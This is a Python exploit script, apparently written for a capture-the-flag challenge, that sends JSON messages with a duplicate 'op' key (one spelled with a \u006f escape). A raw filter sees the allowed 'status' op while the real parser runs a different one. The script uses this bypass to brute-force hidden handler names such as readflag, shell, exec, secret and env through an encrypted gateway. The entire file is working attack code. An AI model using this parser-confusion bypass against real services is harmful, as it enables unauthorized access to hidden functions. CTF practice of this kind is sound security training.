#!/usr/bin/env python3
"""Use the escaped-key duplicate-op bypass (raw scan sees "op":"status", json.loads dispatch X)
as an oracle for handler existence across candidate op names."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

NAMES = ["operator", "operator_status", "opstatus", "operator_access", "access", "oa", "read",
         "readflag", "read_flag", "getflag", "get_flag", "flag", "flag_read", "read_file",
         "file_read", "get_file", "file", "files", "readbox", "read_box", "box", "box_read",
         "boxread", "read_node", "node_read", "read_telemetry", "telemetry_read", "archive",
         "archive_read", "read_archive", "telemetry_archive", "history", "incident", "review",
         "incident_review", "report", "export", "dump", "backup", "snapshot", "debug", "shell",
         "exec", "run", "cmd", "whoami", "me", "login", "auth", "token", "operator_token",
         "access_token", "secret", "key", "keys", "config", "env", "logs", "audit", "nodes",
         "metrics", "rules", "telemetry", "status_operator", "admin", "admin_status", "internal",
         "internal_status", "health", "version", "info", "help", "list", "query", "sql", "db",
         "tables", "schema", "describe", "inspect", "system", "sysinfo", "ps", "hostname", "uname", "id"]

def call_raw(g, pt_bytes):
    g.seq += 1
    seq = g.seq
    iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return st, body.decode(errors="replace")[:200]
    j = json.loads(body)
    if "error" in j:
        return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    pt2 = g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"]))
    return st, pt2.decode()

def main():
    g = gw.Gateway(); g.boot()
    hits = 0
    for name in NAMES:
        pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":{}}').encode()
        try:
            st, body = call_raw(g, pt)
        except Exception as e:
            print("EXC", name, str(e)[:80], flush=True); time.sleep(2); continue
        if st == 400 and "bad envelope" in body:
            pass  # not a handler
        else:
            hits += 1
            print("HIT", name, "->", st, body[:300], flush=True)
        time.sleep(0.7)
    print("done hits", hits, flush=True)

if __name__ == '__main__':
    main()
